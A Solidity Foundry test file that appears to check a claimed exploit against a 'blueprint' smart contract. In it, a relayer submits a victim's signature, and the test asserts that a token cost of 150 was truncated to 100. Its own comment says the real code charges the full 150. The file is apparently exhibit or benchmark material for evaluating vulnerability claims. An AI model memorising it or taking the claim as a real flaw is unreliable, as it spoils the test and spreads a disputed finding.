// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9118_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Owner configures payment token and cost 150
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 150);

        // Victim funds and approves
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 pid = bytes32(uint256(0x1234));

        (bytes memory sig, ) = generateSignature(pid, base64Proposal, serverURL);

        // Relayer submits victim's signature
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, base64Proposal, address(0), serverURL, address(mockToken), sig);

        uint256 spent = 1000e18 - mockToken.balanceOf(victim);
        // Claim: cost truncated from 150 to 100. Actual code charges full 150.
        assertEq(spent, 100, "cost was not truncated to 100");
    }
}
